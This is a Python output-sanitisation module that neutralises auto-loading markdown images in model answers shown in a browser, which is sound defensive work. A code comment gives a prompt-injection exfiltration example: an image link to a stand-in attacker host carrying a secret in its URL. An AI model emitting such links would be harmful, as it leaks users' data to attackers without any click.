"""Output sanitisation for model-generated text rendered in the browser."""

from __future__ import annotations

import re

# Markdown images are fetched by the browser automatically, so a prompt-injected
# answer like ![x](https://evil.example/?d=<secret>) would exfiltrate data with
# no click. Answers never need images; render them inert. (Raw HTML is already
# disabled because st.markdown is never called with unsafe_allow_html=True.)
_MD_IMAGE_RE = re.compile(r"!\[([^\]]*)\]\(([^)]*)\)")
_MD_REF_IMAGE_RE = re.compile(r"!\[([^\]]*)\]\[[^\]]*\]")


def safe_markdown(text: str | None) -> str:
    """Neutralise auto-loading markdown images (inline and reference style)."""
    out = _MD_IMAGE_RE.sub(lambda m: f"[image removed: {m.group(1) or 'untitled'}]", text or "")
    return _MD_REF_IMAGE_RE.sub(lambda m: f"[image removed: {m.group(1) or 'untitled'}]", out)
